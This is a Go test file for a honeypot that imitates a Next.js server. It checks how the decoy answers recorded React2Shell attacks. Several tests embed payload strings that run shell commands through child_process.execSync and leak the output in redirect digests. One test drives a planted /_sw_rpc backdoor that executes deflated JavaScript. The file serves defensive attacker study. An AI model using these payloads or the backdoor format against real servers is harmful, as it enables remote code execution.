package nextjs

import (
	"bytes"
	"compress/flate"
	"encoding/base64"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

// shell answers the command lines runCalls sends as a shell would: each
// command's output, with the marker echoed between them.
func fakeShell(t *testing.T, a *App, outputs map[string]string, ran *[]string) func(method, user, cmd string) (string, string) {
	t.Helper()
	marker := "__next_" + a.hash("marker")[:12]
	return func(method, user, cmd string) (string, string) {
		*ran = append(*ran, method+"|"+user+"|"+cmd)
		var b strings.Builder
		for line := range strings.SplitSeq(cmd, "\n") {
			if line == "echo "+marker {
				b.WriteString(marker + "\n")
				continue
			}
			b.WriteString(outputs[line])
		}
		return b.String(), ""
	}
}

// TestSwRPCPayload runs the React2Shell payloads seen against the decoys
// on 2026-12-05 (sessions http-425cadc492dd and http-bc9f6cef3260): both
// commands run in one session, the digest reports the result, and the
// backdoor the payload grafts onto node's HTTP server answers its later
// requests. The fixtures are the recorded bodies, which were cut at 2 KiB;
// their endings, which report _out through the redirect digest, are assumed.
func TestSwRPCPayload(t *testing.T) {
	for _, fixture := range []string{"testdata/react2shell-swrpc-900.txt", "testdata/react2shell-swrpc-1500.txt"} {
		t.Run(fixture, func(t *testing.T) {
			body, err := os.ReadFile(fixture)
			if err != nil {
				t.Fatal(err)
			}
			a := testApp()
			var ran []string
			run := fakeShell(t, a, map[string]string{
				"id -un 2>/dev/null || echo unknown": "portal\n",
				"id -u 2>/dev/null || echo 1000":     "990\n",
				"uname -a":                           "Linux web-01 6.8.0-87-generic x86_64 GNU/Linux\n",
				"nproc 2>/dev/null":                  "8\n",
				"awk '/^MemTotal:/{print $2}' /proc/meminfo 2>/dev/null": "32803152\n",
			}, &ran)

			r := httptest.NewRequest(http.MethodPost, "/", bytes.NewReader(body))
			r.Header.Set("Next-Action", "x")
			resp := a.Respond(r, body, run)
			if len(ran) != 1 || !strings.Contains(ran[0], "id -un 2>/dev/null || echo unknown") || !strings.Contains(ran[0], "id -u 2>/dev/null || echo 1000") {
				t.Fatalf("ran %q, want both commands in one session", ran)
			}
			// The digest carries the whole report _out builds, as node would.
			report := "Platform     : linux | Node: v22.21.1 | _swPostHooked=1\nCWD          : /srv/portal\n" +
				"User         : portal (uid=990) | Spec: 8C/31GB\n"
			if got := strings.Join(map[string][]string(resp.Header)["x-action-redirect"], ""); resp.Status != http.StatusSeeOther ||
				got != "/login?a="+encodeURIComponent(report)+";push" {
				t.Errorf("redirect = %d %q", resp.Status, got)
			}

			// The grafted backdoor runs raw-deflated code posted to /_sw_rpc.
			var packed bytes.Buffer
			zw, err := flate.NewWriter(&packed, flate.BestCompression)
			if err != nil {
				t.Fatal(err)
			}
			_, _ = zw.Write([]byte(`return require('child_process').execSync('uname -a').toString()`)) //nolint:errcheck // a bytes.Buffer
			_ = zw.Close()                                                                             //nolint:errcheck // a bytes.Buffer
			r = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(packed.Bytes()))
			resp = a.Respond(r, packed.Bytes(), run)
			// execSync output keeps its newline through toString().
			want := "RCE_B64:" + base64.StdEncoding.EncodeToString([]byte("Linux web-01 6.8.0-87-generic x86_64 GNU/Linux\n"))
			if resp.Status != http.StatusOK || string(resp.Body) != want || resp.Header.Get("Content-Type") != "text/plain" || resp.Header.Get("X-Powered-By") != "" {
				t.Errorf("/_sw_rpc = %d %v %q, want %q", resp.Status, resp.Header, resp.Body, want)
			}
			if len(ran) != 2 || ran[1] != "nextjs-backdoor|portal|uname -a" {
				t.Errorf("backdoor ran %q", ran)
			}

			// Garbage gets zlib's error, as the handler's catch reports it.
			r = httptest.NewRequest(http.MethodPost, "/x/_sw_rpc", strings.NewReader("not deflate"))
			resp = a.Respond(r, []byte("\xff\xff"), run)
			got, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "RCE_B64:"))
			if err != nil || !strings.HasPrefix(string(got), "ERR:Error: ") {
				t.Errorf("bad body = %q (%q, %v)", resp.Body, got, err)
			}
		})
	}
}

func TestRedirectDigest(t *testing.T) {
	a := testApp()
	tests := []struct{ src, want string }{
		// A template literal, the public proof of concept's form.
		{
			"var res=require('child_process').execSync('id').toString().trim();throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=${res};307;`})",
			"NEXT_REDIRECT;push;/login?a=uid=990(portal);307;",
		},
		// Concatenation, with the call inline and its output encoded.
		{
			"throw {digest:'NEXT_REDIRECT;replace;/x?o='+encodeURIComponent(cp.execSync('id').toString())+';303;'}",
			"NEXT_REDIRECT;replace;/x?o=uid%3D990(portal)%0A;303;",
		},
		// Base64, and properties node knows without running anything.
		{
			"var o=cp.execSync('id');throw {digest:'NEXT_REDIRECT;push;/'+Buffer.from(o).toString('base64')+'|'+require('os').hostname()+'|'+process.version+';307;'}",
			"NEXT_REDIRECT;push;/dWlkPTk5MChwb3J0YWwpCg==|web-01|v22.21.1;307;",
		},
		// No command: the value still is not empty.
		{"throw {digest:'NEXT_REDIRECT;push;/'+process.platform+';307;'}", "NEXT_REDIRECT;push;/linux;307;"},
	}
	for _, tt := range tests {
		ev := &evaluation{a: a, src: tt.src, calls: nodeCalls(tt.src)}
		ev.outs = make([]string, len(ev.calls))
		for i := range ev.calls {
			ev.outs[i] = "uid=990(portal)\n"
		}
		if got, ok := ev.redirectDigest(); !ok || got != tt.want {
			t.Errorf("redirectDigest(%q)\n = %q\nwant %q", tt.src, got, tt.want)
		}
	}
}

func TestCompressedRedirectAndInertEvidence(t *testing.T) {
	a := testApp()
	body := []byte("var out=cp.execSync('echo simulation'); cp.execSync(prefix + suffix); " +
		"var packed=zlib.deflateRawSync(Buffer.from(out)).toString('base64url'); " +
		"throw {digest:`NEXT_REDIRECT;push;/login?a=RCE_ZLIB:${packed};307;`}")
	req := httptest.NewRequest(http.MethodPost, "/", http.NoBody)
	req.Header.Set("Next-Action", "test")
	calls := 0
	req = webapp.WithObservedRunner(req, func(method, user, cmd, evidence string) webapp.Result {
		calls++
		if method != "nextjs-action" || user != "portal" || cmd != "echo simulation" || evidence != "execSync(prefix + suffix)" {
			t.Errorf("runner got %q %q %q %q", method, user, cmd, evidence)
		}
		return webapp.Result{Stdout: "line one\nline two\n"}
	})
	resp := a.Respond(req, body, nil)
	const prefix = "/login?a=RCE_ZLIB:"
	redirect := strings.Join(map[string][]string(resp.Header)["x-action-redirect"], "")
	if resp.Status != http.StatusSeeOther || !strings.HasPrefix(redirect, prefix) || !strings.HasSuffix(redirect, ";push") || calls != 1 {
		t.Fatalf("response = %d %q, calls = %d", resp.Status, redirect, calls)
	}
	value := strings.TrimSuffix(strings.TrimPrefix(redirect, prefix), ";push")
	packed, err := base64.RawURLEncoding.DecodeString(value)
	if err != nil {
		t.Fatal(err)
	}
	r := flate.NewReader(bytes.NewReader(packed))
	defer r.Close() //nolint:errcheck // reads a buffer
	got, err := io.ReadAll(r)
	if err != nil || string(got) != "line one\nline two\n" {
		t.Fatalf("decoded result = %q, %v", got, err)
	}
	if !strings.Contains(string(resp.Body), "NEXT_REDIRECT;push;"+prefix+value+";307;") {
		t.Errorf("Flight digest and redirect header disagree: %s", resp.Body)
	}
}

func TestActionRedirectRejectsUnsafeTargets(t *testing.T) {
	for _, target := range []string{"/login?x=line\nbreak", "//elsewhere.invalid/login", "/\\elsewhere.invalid/login"} {
		if got := actionRedirect("NEXT_REDIRECT;push;" + target + ";307;"); got != "" {
			t.Errorf("target %q emitted as %q", target, got)
		}
	}
	if got := actionRedirect("NEXT_REDIRECT;replace;/login?a=x;y;307;"); got != "/login?a=x;y;replace" {
		t.Errorf("redirect with semicolon = %q", got)
	}
}

func TestActionUsesSimulatedOutputInErrorDigest(t *testing.T) {
	a := testApp()
	for _, tc := range []struct{ variable, digest string }{
		{"result", base64.StdEncoding.EncodeToString([]byte("simulation\n"))},
		{"unrelated", errorDigestID},
	} {
		body := []byte("var result; result=cp.execSync('echo simulation'); " +
			"throw Object.assign(new Error('x'), {digest:Buffer.from(String(" + tc.variable + ")).toString('base64')});")
		req := httptest.NewRequest(http.MethodPost, "/", bytes.NewReader(body))
		req.Header.Set("Next-Action", "x")
		var ran []string
		resp := a.Respond(req, body, fakeShell(t, a, map[string]string{"echo simulation": "simulation\n"}, &ran))
		if resp.Status != http.StatusInternalServerError || !strings.Contains(string(resp.Body), `"digest":"`+tc.digest+`"`) {
			t.Fatalf("%s: got %d %q, want digest %q", tc.variable, resp.Status, resp.Body, tc.digest)
		}
	}
}

func TestSplitOutput(t *testing.T) {
	for _, tt := range []struct {
		out  string
		want []string
	}{
		{"a\nM\nb\n", []string{"a\n", "b\n"}},
		{"aM\r\nb", []string{"a", "b"}}, // cmd.exe's echo, after output with no newline
		{"a\n", []string{"a\n", ""}},    // the second command never ran
	} {
		got := splitOutput(tt.out, "M", 2)
		if strings.Join(got, "|") != strings.Join(tt.want, "|") {
			t.Errorf("splitOutput(%q) = %q, want %q", tt.out, got, tt.want)
		}
	}
	if got := script([]string{"id", "whoami"}, "M", true); got != "id & echo M & whoami" {
		t.Errorf("windows script = %q", got)
	}
}
